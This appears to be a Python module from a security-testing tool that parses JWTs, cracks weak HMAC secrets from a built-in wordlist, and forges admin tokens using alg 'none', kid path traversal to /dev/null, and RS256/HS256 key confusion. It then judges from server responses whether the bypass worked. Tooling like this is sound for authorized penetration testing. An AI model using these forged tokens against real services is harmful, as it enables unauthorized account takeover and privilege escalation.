"""JWT & Cryptographic Authentication Engine for AegisCore.

Provides automated inspection, active probe generation, offline HMAC secret
cracking, and differential verification for JSON Web Token (JWT) vulnerabilities:
- Algorithm "none" signature bypass (RFC 7519 / CVE-2015-9235 pattern)
- Weak HMAC-SHA256 secret dictionary cracking & token forgery
- Key ID (kid) directory traversal & SQL injection probe generation
- Algorithm confusion (RS256 verified as HS256 using public key)
- Token claim tampering & privilege escalation
- Information disclosure (credentials or hashes exposed in JWT payload)
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import logging
import re
from typing import Any, Dict, List, Optional, Tuple, Union
from urllib.parse import urlsplit

from pydantic import BaseModel, Field

logger = logging.getLogger(__name__)

# Standard default / common secrets for offline HMAC dictionary cracking
DEFAULT_JWT_SECRETS = [
    "secret", "jwt_secret", "password", "admin", "123456", "supersecret",
    "juice-shop", "owasp", "OWASP Juice Shop", "token", "default", "changeme",
    "development", "test", "jwt", "key", "root", "guest", "qwerty", "12345678",
    "app_secret", "auth_secret", "session", "mysecret", "secretkey", "jwtsecret",
    "secret1", "password123", "administrator", "master", "public", "private",
]

# Sensitive keys to inspect inside JWT payloads (credential leakage)
SENSITIVE_CLAIM_KEYS = {
    "password", "passwd", "pwd", "hash", "password_hash", "salt",
    "totpsecret", "totp_secret", "secret", "private_key", "api_key",
    "credit_card", "ssn",
}

_JWT_REGEX = re.compile(
    r"(?:Bearer\s+)?(eyJ[A-Za-z0-9_-]{4,}\.eyJ[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*)"
)


class JwtTokenInspection(BaseModel):
    """Detailed structural inspection of a JSON Web Token."""
    raw_token: str
    header: Dict[str, Any] = Field(default_factory=dict)
    payload: Dict[str, Any] = Field(default_factory=dict)
    signature: str = ""
    algorithm: str = "unknown"
    has_signature: bool = True
    issues: List[str] = Field(default_factory=list)
    is_expired: bool = False
    has_sensitive_data: bool = False
    sensitive_data_details: List[str] = Field(default_factory=list)


class JwtProbe(BaseModel):
    """Specification of an active JWT probe test token."""
    probe_type: str  # "alg_none", "weak_secret", "privilege_escalation", "kid_injection", "key_confusion"
    token: str
    description: str
    target_claim: str = ""
    expected_status: int = 200


class JwtVerdict(BaseModel):
    """Differential evaluation verdict for a JWT security test."""
    verdict: str  # "CONFIRMED" | "SECURE" | "INCONCLUSIVE" | "INFO"
    vuln_type: str = "none"  # "jwt_none_algorithm" | "jwt_weak_secret" | "jwt_privilege_escalation" | "jwt_sensitive_exposure" | "jwt_kid_injection"
    confidence: float = 0.0
    evidence: str = ""
    cracked_secret: Optional[str] = None
    baseline_status: int = 0
    probe_status: int = 0
    endpoint: str = ""
    details: Dict[str, Any] = Field(default_factory=dict)


def b64url_encode(data: Union[bytes, str]) -> str:
    """Encode bytes or string using base64url without '=' padding."""
    b = data.encode("utf-8") if isinstance(data, str) else data
    return base64.urlsafe_b64encode(b).decode("ascii").rstrip("=")


def b64url_decode(segment: str) -> bytes:
    """Decode base64url string with flexible padding."""
    s = (segment or "").strip()
    rem = len(s) % 4
    if rem > 0:
        s += "=" * (4 - rem)
    return base64.urlsafe_b64decode(s.encode("ascii"))


def parse_jwt(token: str) -> Optional[Tuple[Dict[str, Any], Dict[str, Any], str]]:
    """Parse a dot-separated JWT into (header, payload, signature_segment)."""
    if not token or not isinstance(token, str):
        return None
    clean = token.strip()
    if clean.lower().startswith("bearer "):
        clean = clean[7:].strip()
    parts = clean.split(".")
    if len(parts) < 2 or len(parts) > 3:
        return None
    try:
        hdr = json.loads(b64url_decode(parts[0]).decode("utf-8"))
        pay = json.loads(b64url_decode(parts[1]).decode("utf-8"))
        sig = parts[2] if len(parts) == 3 else ""
        if isinstance(hdr, dict) and isinstance(pay, dict):
            return hdr, pay, sig
    except Exception:
        return None
    return None


def inspect_jwt(token: str) -> Optional[JwtTokenInspection]:
    """Deterministically analyze a JWT for structural defects and sensitive leaks."""
    parsed = parse_jwt(token)
    if not parsed:
        return None
    hdr, pay, sig = parsed
    alg = str(hdr.get("alg", "")).strip()

    issues: List[str] = []
    sensitive_details: List[str] = []

    # 1. Algorithm defects
    if not alg or alg.lower() == "none":
        issues.append("Unsigned token: algorithm is 'none' or missing")
    if not sig:
        issues.append("Empty signature segment")

    # 2. Key ID & Header injections
    kid = str(hdr.get("kid", ""))
    if "../" in kid or "..\\" in kid:
        issues.append(f"Directory traversal sequence detected in 'kid': {kid}")
    if any(k in hdr for k in ("jku", "jwk", "x5u", "x5c")):
        issues.append(f"Untrusted header injection parameter present: {[k for k in ('jku', 'jwk', 'x5u', 'x5c') if k in hdr]}")

    # 3. Expiration check
    import time
    is_expired = False
    exp = pay.get("exp")
    if exp is not None:
        try:
            if float(exp) < time.time():
                is_expired = True
                issues.append("Token is expired according to 'exp' claim")
        except (ValueError, TypeError):
            pass
    else:
        issues.append("Missing 'exp' expiration claim")

    # 4. Sensitive credential leakage in payload
    def _scan_sensitive(obj: Any, prefix: str = "") -> None:
        if isinstance(obj, dict):
            for k, v in obj.items():
                full_k = f"{prefix}.{k}" if prefix else k
                low_k = k.lower().replace("_", "").replace("-", "")
                if any(s.replace("_", "") in low_k for s in SENSITIVE_CLAIM_KEYS):
                    val_str = str(v)
                    # Don't flag empty values or booleans
                    if val_str and val_str not in ("None", "null", "false", "true", "0", ""):
                        sensitive_details.append(f"{full_k} (value length: {len(val_str)})")
                _scan_sensitive(v, full_k)
        elif isinstance(obj, list):
            for i, elem in enumerate(obj):
                _scan_sensitive(elem, f"{prefix}[{i}]")

    _scan_sensitive(pay)
    has_sensitive = bool(sensitive_details)
    if has_sensitive:
        issues.append(f"Sensitive credential data exposed in JWT payload: {sensitive_details}")

    return JwtTokenInspection(
        raw_token=token.strip(),
        header=hdr,
        payload=pay,
        signature=sig,
        algorithm=alg,
        has_signature=bool(sig),
        issues=issues,
        is_expired=is_expired,
        has_sensitive_data=has_sensitive,
        sensitive_data_details=sensitive_details,
    )


def crack_jwt_secret(
    token: str,
    wordlist: Optional[List[str]] = None,
) -> Optional[str]:
    """Offline dictionary attack against HMAC-SHA256 (HS256) signed JWT tokens.
    
    Returns the cracked secret string if found, else None.
    """
    clean = token.strip()
    if clean.lower().startswith("bearer "):
        clean = clean[7:].strip()
    parts = clean.split(".")
    if len(parts) != 3 or not parts[2]:
        return None

    parsed = parse_jwt(clean)
    if not parsed:
        return None
    hdr, _, _ = parsed
    alg = str(hdr.get("alg", "")).upper()
    if alg not in ("HS256", "HS384", "HS512"):
        return None

    hash_func = (
        hashlib.sha256 if alg == "HS256" else
        (hashlib.sha384 if alg == "HS384" else hashlib.sha512)
    )

    signing_input = f"{parts[0]}.{parts[1]}".encode("ascii")
    try:
        target_sig = b64url_decode(parts[2])
    except Exception:
        return None

    secrets_to_test = list(wordlist or DEFAULT_JWT_SECRETS)

    for cand in secrets_to_test:
        cand_bytes = cand.encode("utf-8")
        computed = hmac.new(cand_bytes, signing_input, hash_func).digest()
        if hmac.compare_digest(computed, target_sig):
            logger.info(f"[JWT_ENGINE] Successfully cracked JWT secret: '{cand}' (algorithm={alg})")
            return cand

    return None


def _forge_elevated_payload(payload: Dict[str, Any], email_domain: str = "juice-sh.op") -> Dict[str, Any]:
    """Create a deep copy of payload with administrative / privileged attributes."""
    elevated = json.loads(json.dumps(payload))

    # Elevate nested 'data' if present (Juice Shop pattern)
    if isinstance(elevated.get("data"), dict):
        d = elevated["data"]
        d["role"] = "admin"
        d["isAdmin"] = True
        d["admin"] = True
        if "id" in d and isinstance(d["id"], (int, str)):
            d["id"] = 1
        if "email" in d and "@" in str(d["email"]):
            d["email"] = f"admin@{email_domain}"

    # Elevate top-level claims
    if "role" in elevated:
        elevated["role"] = "admin"
    if "roles" in elevated and isinstance(elevated["roles"], list):
        if "admin" not in elevated["roles"]:
            elevated["roles"].append("admin")
    elevated["isAdmin"] = True
    elevated["admin"] = True
    if "email" in elevated and "@" in str(elevated["email"]):
        elevated["email"] = f"admin@{email_domain}"

    return elevated


def generate_jwt_probes(
    base_token: str,
    *,
    secret: Optional[str] = None,
    public_key_pem: Optional[str] = None,
    email_domain: str = "juice-sh.op",
) -> List[JwtProbe]:
    """Generate a comprehensive matrix of test probe tokens."""
    parsed = parse_jwt(base_token)
    if not parsed:
        return []
    hdr, pay, _ = parsed
    probes: List[JwtProbe] = []

    elevated_pay = _forge_elevated_payload(pay, email_domain=email_domain)
    enc_elevated = b64url_encode(json.dumps(elevated_pay, separators=(",", ":")))
    enc_original = b64url_encode(json.dumps(pay, separators=(",", ":")))

    jwtn3d_pay = json.loads(json.dumps(elevated_pay))
    if isinstance(jwtn3d_pay.get("data"), dict):
        jwtn3d_pay["data"]["email"] = f"jwtn3d@{email_domain}"
    jwtn3d_pay["email"] = f"jwtn3d@{email_domain}"
    enc_jwtn3d = b64url_encode(json.dumps(jwtn3d_pay, separators=(",", ":")))

    # 1. Algorithm "none" signature bypass (RFC 7519 case variants)
    for none_alg in ("none", "None", "NONE", "nOnE"):
        none_hdr = dict(hdr)
        none_hdr["alg"] = none_alg
        enc_none_hdr = b64url_encode(json.dumps(none_hdr, separators=(",", ":")))

        # Probe with elevated payload and empty signature (trailing dot)
        token_elevated = f"{enc_none_hdr}.{enc_elevated}."
        probes.append(JwtProbe(
            probe_type="alg_none",
            token=token_elevated,
            description=f"Unsigned token with alg='{none_alg}' and administrative claims",
            target_claim="role=admin",
        ))

        token_jwtn3d = f"{enc_none_hdr}.{enc_jwtn3d}."
        probes.append(JwtProbe(
            probe_type="alg_none",
            token=token_jwtn3d,
            description=f"Unsigned token with alg='{none_alg}' and jwtn3d claims",
            target_claim="email=jwtn3d",
        ))

        # Probe with original payload (testing pure signature bypass without claim change)
        token_orig = f"{enc_none_hdr}.{enc_original}."
        probes.append(JwtProbe(
            probe_type="alg_none",
            token=token_orig,
            description=f"Unsigned token with alg='{none_alg}' and original claims",
        ))

    # 2. Weak Secret Cracking & Forgery (if cracked or provided)
    active_secret = secret or crack_jwt_secret(base_token)
    if active_secret is not None:
        hs_hdr = dict(hdr)
        hs_hdr["alg"] = "HS256"
        enc_hs_hdr = b64url_encode(json.dumps(hs_hdr, separators=(",", ":")))
        signing_input = f"{enc_hs_hdr}.{enc_elevated}".encode("ascii")
        sig = b64url_encode(hmac.new(active_secret.encode("utf-8"), signing_input, hashlib.sha256).digest())
        forged_hs256 = f"{signing_input.decode('ascii')}.{sig}"

        probes.append(JwtProbe(
            probe_type="weak_secret",
            token=forged_hs256,
            description=f"Forged HS256 admin token signed with cracked secret '{active_secret}'",
            target_claim="role=admin",
        ))

    # 3. Key ID (kid) Traversal probe (/dev/null -> signed with empty secret)
    kid_hdr = dict(hdr)
    kid_hdr["alg"] = "HS256"
    kid_hdr["kid"] = "../../../../../../dev/null"
    enc_kid_hdr = b64url_encode(json.dumps(kid_hdr, separators=(",", ":")))
    signing_input_kid = f"{enc_kid_hdr}.{enc_elevated}".encode("ascii")
    sig_kid = b64url_encode(hmac.new(b"", signing_input_kid, hashlib.sha256).digest())
    token_kid = f"{signing_input_kid.decode('ascii')}.{sig_kid}"

    probes.append(JwtProbe(
        probe_type="kid_injection",
        token=token_kid,
        description="Key ID traversal probe using kid='/dev/null' signed with empty secret",
        target_claim="kid_traversal",
    ))

    # 4. Key Confusion Probe (RS256 verified as HS256 using public key PEM as secret)
    if public_key_pem:
        kc_hdr = dict(hdr)
        kc_hdr["alg"] = "HS256"
        enc_kc_hdr = b64url_encode(json.dumps(kc_hdr, separators=(",", ":")))
        signing_input_kc = f"{enc_kc_hdr}.{enc_elevated}".encode("ascii")
        sig_kc = b64url_encode(hmac.new(public_key_pem.encode("utf-8"), signing_input_kc, hashlib.sha256).digest())
        token_kc = f"{signing_input_kc.decode('ascii')}.{sig_kc}"

        probes.append(JwtProbe(
            probe_type="key_confusion",
            token=token_kc,
            description="Algorithm key confusion probe: RS256 token signed via HS256 with public key",
            target_claim="role=admin",
        ))

    return probes


def evaluate_jwt_probe_differential(
    baseline_res: Dict[str, Any],
    probe_res: Dict[str, Any],
    probe: JwtProbe,
    *,
    target_url: str = "",
    cracked_secret: Optional[str] = None,
) -> JwtVerdict:
    """Evaluate differential responses between baseline and probe token replay."""
    base_status = int(baseline_res.get("status_code", 0) or 0)
    probe_status = int(probe_res.get("status_code", 0) or 0)
    probe_body = str(probe_res.get("body", "") or "")
    probe_low = probe_body.lower()

    summary = {
        "probe_type": probe.probe_type,
        "description": probe.description,
        "baseline_status": base_status,
        "probe_status": probe_status,
        "probe_body_len": len(probe_body),
        "target_url": target_url,
        "cracked_secret": cracked_secret,
    }

    # Expected secure response: server rejects forged/unsigned token with 401 or 403
    if probe_status in (401, 403):
        return JwtVerdict(
            verdict="SECURE",
            vuln_type="none",
            confidence=0.9,
            evidence=f"Server properly rejects forged {probe.probe_type} token with HTTP {probe_status}.",
            cracked_secret=cracked_secret,
            baseline_status=base_status,
            probe_status=probe_status,
            endpoint=target_url,
            details=summary,
        )

    # If probe returns HTTP 2xx, analyze whether it granted unauthorized access
    if 200 <= probe_status < 300:
        # Check for soft error disguised as 200 OK
        soft_errors = ("invalid token", "jwt expired", "signature verification failed", "unauthorized", "login")
        if any(err in probe_low for err in soft_errors) and len(probe_body) < 250:
            return JwtVerdict(
                verdict="SECURE",
                vuln_type="none",
                confidence=0.8,
                evidence=f"Soft authorization error detected in 200 response body for {probe.probe_type}.",
                cracked_secret=cracked_secret,
                baseline_status=base_status,
                probe_status=probe_status,
                endpoint=target_url,
                details=summary,
            )

        # Vulnerability confirmed! Map specific subtype
        vuln_type_map = {
            "alg_none": "jwt_none_algorithm",
            "weak_secret": "jwt_weak_secret",
            "kid_injection": "jwt_kid_injection",
            "key_confusion": "jwt_key_confusion",
            "privilege_escalation": "jwt_privilege_escalation",
        }
        v_type = vuln_type_map.get(probe.probe_type, "jwt_signature_bypass")

        evidence = (
            f"JWT Vulnerability verified on {target_url}: "
            f"Server accepted {probe.description} with HTTP {probe_status} ({len(probe_body)} bytes)."
        )
        if cracked_secret:
            evidence += f" Signature forged using cracked dictionary secret '{cracked_secret}'."

        return JwtVerdict(
            verdict="CONFIRMED",
            vuln_type=v_type,
            confidence=0.95,
            evidence=evidence,
            cracked_secret=cracked_secret,
            baseline_status=base_status,
            probe_status=probe_status,
            endpoint=target_url,
            details=summary,
        )

    return JwtVerdict(
        verdict="INCONCLUSIVE",
        vuln_type="none",
        confidence=0.3,
        evidence=f"Probe returned status HTTP {probe_status}; insufficient proof for JWT bypass.",
        cracked_secret=cracked_secret,
        baseline_status=base_status,
        probe_status=probe_status,
        endpoint=target_url,
        details=summary,
    )


def create_jwt_validation_fact(
    verdict: JwtVerdict,
    tool: str = "local_http_fetch",
    evidence_ref: str = "",
) -> Dict[str, Any]:
    """Create a canonical validation fact record for validation.py, planner.py, and synthesis.py."""
    return {
        "type": "jwt_confirmed",
        "target": verdict.endpoint,
        "fact": f"jwt authentication flaw confirmed on {verdict.endpoint}: {verdict.evidence}",
        "source_tool": tool,
        "evidence_ref": evidence_ref,
        "validator_id": "jwt_probe",
        "vulnerability_class": "web_authentication",
        "result_class": "CONFIRMED",
        "confidence": verdict.confidence,
        "vuln_type": verdict.vuln_type,
        "cracked_secret": verdict.cracked_secret,
        "jwt_proof": verdict.details,
    }
